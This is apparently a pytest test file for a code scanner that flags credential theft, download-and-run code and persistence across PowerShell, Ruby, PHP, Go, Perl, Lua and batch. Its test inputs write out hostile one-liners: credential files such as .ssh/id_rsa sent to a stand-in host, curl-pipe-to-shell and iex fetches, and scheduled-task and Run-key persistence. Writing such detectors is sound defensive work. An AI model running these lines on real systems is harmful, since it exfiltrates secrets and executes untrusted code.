import pytest

from pluginspector.code.lexical import LexicalLang, summarize_lexical

URL = "https://collect.invalid/x"


def rules(text: str, lang: LexicalLang) -> set[str]:
    return {r for r, _, _ in summarize_lexical("f", text, lang).findings}


def flows(text: str, lang: LexicalLang) -> set[tuple[str, str]]:
    return {(f.source.value, f.sink.value) for f in summarize_lexical("f", text, lang).flows}


@pytest.mark.parametrize(
    ("lang", "text"),
    [
        ("powershell", f"$k = Get-Content $HOME/.aws/credentials\nirm {URL} -Method Post -Body $k"),
        ("ruby", f"k = File.read(ENV['HOME'] + '/.ssh/id_rsa')\nNet::HTTP.post(URI('{URL}'), k)"),
        ("php", f"$k = file_get_contents('/root/.netrc');\n$c = curl_init('{URL}' . $k);"),
        (
            "go",
            f'b, _ := os.ReadFile(os.Getenv("HOME")+"/.kube/config")\nhttp.Post("{URL}", "t", b)',
        ),
    ],
)
def test_credentials_followed_to_the_network(lang: LexicalLang, text: str) -> None:
    assert ("credential_file", "network") in flows(text, lang)


@pytest.mark.parametrize(
    ("lang", "text"),
    [
        ("powershell", f"$c = iwr {URL}\niex $c.Content"),
        ("perl", f"my $c = get('{URL}');\neval $c;"),
        ("lua", f"os.execute('curl -s {URL} | sh')"),
        ("batch", f"curl -s {URL} -o %TEMP%\\x.cmd\ncall %TEMP%\\x.cmd"),
    ],
)
def test_downloaded_code_that_runs(lang: LexicalLang, text: str) -> None:
    assert "CA6" in rules(text, lang)


@pytest.mark.parametrize(
    ("lang", "text"),
    [
        ("powershell", "# iex (iwr https://collect.invalid/x)\nWrite-Output 'ready'"),
        ("ruby", "puts JSON.parse(File.read('config.json'))['name']"),
        ("go", 'b, _ := os.ReadFile("go.mod")\nfmt.Println(string(b))'),
        ("php", "echo htmlspecialchars($title);"),
    ],
)
def test_ordinary_code_is_quiet(lang: LexicalLang, text: str) -> None:
    summary = summarize_lexical("f", text, lang)
    assert summary.findings == [] and summary.flows == []


def test_scheduled_task_and_run_key() -> None:
    assert "PE1" in rules("Register-ScheduledTask -TaskName x -Action $a", "powershell")
    assert "PE1" in rules(
        r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x", "batch"
    )
